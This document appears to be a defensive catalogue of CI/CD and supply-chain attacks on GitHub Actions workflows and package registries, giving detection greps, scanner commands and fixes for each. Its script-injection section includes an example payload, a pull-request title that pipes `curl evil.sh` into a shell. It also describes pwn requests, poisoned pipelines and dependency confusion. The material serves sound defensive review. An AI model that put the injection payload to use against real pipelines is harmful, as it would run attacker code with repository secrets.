# CI/CD & Supply-Chain Defense Catalog

Attackers go after the pipeline because it holds the secrets and publishes the
artifacts: one injectable workflow turns a single bug into a compromise of
every user who installs your release. Shape: **Attack → Detect → Fix →
Validate.**

**Contents**
1. GitHub Actions script injection · 2. `pull_request_target` / `workflow_run`
"pwn requests" · 3. Poisoned pipeline execution · 4. Token & secret hygiene ·
5. Third-party actions, caches & artifacts · 6. Self-hosted runners ·
7. Dependency confusion & typosquatting · 8. Vulnerable dependencies ·
9. Build integrity & provenance · 10. Adding security CI to a project

Start every CI review with a scanner, then read the workflows yourself:

```bash
zizmor .github/workflows/      # GitHub Actions static analysis (pip install zizmor)
actionlint                     # workflow linting, including expression misuse
```

---

## 1. GitHub Actions script injection

**Attack:** `${{ … }}` expressions are expanded *before* the shell runs, so an
attacker-controlled value interpolated into `run:` (or `actions/github-script`'s
`script:`) becomes code. A pull request titled `x"; curl evil.sh | sh; echo "`
runs on your runner with your token.
**Untrusted sources:** `github.event.issue.title` / `.body`,
`github.event.pull_request.title` / `.body` / `.head.ref` / `.head.label`,
`github.event.comment.body`, `github.event.review.body`,
`github.event.review_comment.body`, `github.event.pages.*.page_name`,
`github.event.head_commit.message` / `.author.name` / `.author.email`,
`github.event.commits.*.message`, and `github.head_ref` (branch names can carry
shell metacharacters).
**Detect:**
```bash
grep -rnE '\$\{\{\s*github\.(head_ref|event\.(issue|pull_request|comment|review|review_comment|pages|head_commit|commits))' .github/workflows
```
Triage each hit: inside `run:` or `script:` it is an injection finding; under
`env:` it is the safe pattern; a `ref:` pointing at the PR head inside a
`pull_request_target` workflow is the pwn-request pattern in §2. zizmor reports
the first as `template-injection`.
**Fix:** pass untrusted values through `env:` and reference them as quoted
shell variables, so they stay data:
```yaml
# Vulnerable — the title is pasted into the script before bash parses it
- run: |
    echo "New issue: ${{ github.event.issue.title }}"

# Safe — bash receives the title as the value of a variable
- env:
    TITLE: ${{ github.event.issue.title }}
  run: |
    echo "New issue: $TITLE"
```
(Use a block scalar `run: |` when the command contains `: ` — on a single line
that is invalid YAML.)
**Validate:** `zizmor` reports no `template-injection`; a test issue or PR
titled `$(id)` is echoed literally in the log.

---

## 2. `pull_request_target` / `workflow_run` "pwn requests"

**Attack:** `pull_request_target` runs in the *base* repository's context, with
secrets and a write-capable token. If that workflow checks out the PR's head
and builds, tests, or installs it, any outside contributor runs code with your
secrets. `workflow_run` jobs that download and execute artifacts from an
untrusted run have the same problem.
**Detect:** `grep -rnE 'pull_request_target|workflow_run' .github/workflows`,
then look for `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}`
(or `head.ref`) followed by anything that executes repository code. zizmor
flags these triggers as `dangerous-triggers`.
**Fix:** build untrusted code with plain `pull_request` (no secrets, read-only
token). Reserve `pull_request_target` for metadata tasks (labels, comments) that
never check out or run the PR's code. When a privileged step must follow an
untrusted build, split it: an unprivileged `pull_request` job uploads results,
and a `workflow_run` job treats those artifacts as untrusted *data* — parse and
validate, never execute. Require approval for workflows from first-time
contributors.
**Validate:** no privileged workflow checks out or executes PR-controlled code.

---

## 3. Poisoned pipeline execution (PPE)

**Attack:** *direct* — the attacker edits the workflow file in their branch or
PR. *Indirect* — they edit a file the pipeline runs: `package.json` scripts
(`preinstall`, `postinstall`, `test`), a `Makefile`, `setup.py`/build backend,
`conftest.py`, Gradle/Maven build files, pre-commit hooks, Dockerfiles, test
fixtures.
**Fix:** never run untrusted-branch code in a job that holds secrets or a write
token; branch protection with required reviews, and `CODEOWNERS` covering
`.github/` and build files; `npm ci --ignore-scripts` where dependencies don't
need install scripts; keep deploy secrets in jobs gated by protected
environments (`environment:` with required reviewers); separate build and
release pipelines.
**Validate:** a PR that edits `package.json` scripts or the `Makefile` cannot
reach any secret (check which jobs run for PRs and what they can read).

---

## 4. Token & secret hygiene

- Least privilege by default: `permissions: contents: read` at the top of every
  workflow, elevated per job only where needed. Never `write-all`.
- Secrets only in the jobs and steps that need them; deploy credentials behind
  protected environments; avoid `secrets: inherit` for reusable workflows.
- Prefer OIDC federation (`permissions: id-token: write` plus a cloud role
  trust policy) over long-lived cloud keys.
- `actions/checkout` with `persist-credentials: false` when the job doesn't
  push, so the token isn't left in `.git/config` where artifacts or later steps
  can pick it up.
- Never print secrets: watch `set -x`, debug logging, and artifacts or caches
  that capture `.env` files or credential stores. Masking is best-effort, not a
  guarantee.
- Anything that ever appeared in a log is compromised — rotate it.
**Detect:** `grep -rnE 'write-all|secrets: inherit|set -x|persist-credentials' .github/workflows`,
and workflows with no `permissions:` key at all (they get the repository
default, which may be read-write). zizmor reports these as
`excessive-permissions` and, for persisted checkout credentials, `artipacked`.

---

## 5. Third-party actions, caches & artifacts

- Pin every action to a full commit SHA with a version comment
  (`uses: actions/checkout@<40-char-sha> # v4.2.2`). Tags can be moved: in the
  March 2025 `tj-actions/changed-files` compromise (CVE-2025-30066) existing
  tags were repointed at a commit that dumped CI secrets into build logs.
  Dependabot's `github-actions` ecosystem keeps SHA pins up to date.
- Prefer official or well-maintained actions and read what an action does
  before granting it secrets.
- Caches: don't restore caches written by untrusted (PR) runs into release
  jobs; scope cache keys by trust level.
- Artifacts from untrusted runs are untrusted input (see §2).
**Detect:**
```bash
# Actions and reusable workflows referenced by tag/branch instead of a 40-hex SHA
grep -rnE '^\s*-?\s*uses:\s*[^.@][^@]*@' .github/workflows | grep -vE '@[0-9a-f]{40}' | grep -v 'docker://'
```
zizmor reports the same as `unpinned-uses`.

---

## 6. Self-hosted runners

Never attach persistent self-hosted runners to public repositories: any fork PR
can run code on the host. Use ephemeral (just-in-time) runners, an isolated
network, no long-lived credentials on the machine, and separate runner groups
per trust level.

---

## 7. Dependency confusion & typosquatting

**Attack:** publish a public package with the same name as one of your internal
packages and a higher version; resolvers that merge registries pick the public
one and run its install script inside your build. Typosquats (`reqeusts`) catch
mistyped installs.
**Fix:**
- **npm:** scope internal packages (`@yourorg/pkg`) and map the scope to your
  registry in `.npmrc` (`@yourorg:registry=https://npm.internal.example/`);
  register your scope on the public registry so nobody else can.
- **pip:** use a single `--index-url` pointing at a proxy/curated index;
  `--extra-index-url` merges indexes and is exactly what confusion exploits.
  Pin with hashes (`--require-hashes`).
- **NuGet / Maven / Gradle:** package source mapping or repository content
  filtering so internal names resolve only from your feed.
- Commit lockfiles; install with `npm ci` / hash-pinned `pip install`; review
  new dependencies (age, maintainers, downloads, install scripts) before adding
  them.
**Detect:** list internal package names from manifests and check whether each
exists on the public registry; look for `extra-index-url` in `pip.conf`,
`requirements*.txt`, and CI files, and for unscoped internal npm packages.

---

## 8. Vulnerable dependencies

```bash
osv-scanner scan source -r .     # all ecosystems: npm, PyPI, Go, Maven, Cargo, RubyGems, NuGet, …
npm audit --omit=dev             # Node
pip-audit -r requirements.txt    # Python (pip-audit . for a pyproject project)
govulncheck ./...                # Go — reports only vulnerabilities your code can reach
cargo audit                      # Rust
bundle-audit check --update      # Ruby
```
**Fix:** upgrade to a patched version. If none exists, check whether the
vulnerable code is reachable, mitigate, and record an *expiring* accepted-risk
entry with a reason, so the exception is reviewed rather than forgotten:
```toml
# osv-scanner.toml
[[IgnoredVulns]]
id = "GHSA-xxxx-xxxx-xxxx"
effectiveUntil = 2026-06-30   # exception expires; the build fails again after this date
reason = "Vulnerable parser never receives user input; upgrade blocked by #123"
```
(`pip-audit --ignore-vuln ID` and npm `overrides` are the per-tool equivalents.)
**Validate:** CI fails on a new high/critical advisory, and a scheduled weekly
run catches advisories published after the last push.

---

## 9. Build integrity & provenance

- Reproducible, lockfile-driven builds; generate an SBOM (CycloneDX or SPDX —
  `osv-scanner` can emit both with `--format cyclonedx-1` / `spdx-2-3`).
- Sign artifacts and publish provenance: Sigstore/cosign, SLSA provenance,
  `npm publish --provenance`, PyPI Trusted Publishing (OIDC instead of a stored
  API token).
- Protect releases: tag protection rules, required reviews on release branches,
  2FA for every maintainer, and publishing only from CI.

---

## 10. Adding security CI to a project

The skill ships `assets/security-ci.yml`, a GitHub Actions workflow you can copy
to the project's `.github/workflows/`:

| Job | What it catches | When it has nothing to do |
|---|---|---|
| Semgrep | SAST (`p/security-audit`) + committed secrets (`p/secrets`) | scans whatever source exists |
| npm audit | high/critical advisories in Node deps | skips without `package.json` |
| pip-audit | known vulnerabilities in Python requirements | skips without `requirements*.txt` / PEP 621 `pyproject.toml` |
| OSV-Scanner | known vulnerabilities across every lockfile in the repo | passes with `--allow-no-lockfiles` |

All actions are pinned by SHA, tool versions are pinned, the OSV-Scanner binary
is checksum-verified, and the token is read-only. It runs on pushes to `main`,
on pull requests, weekly, and on demand. Add a `.github/dependabot.yml` with the
`github-actions` ecosystem so the pins get updated.
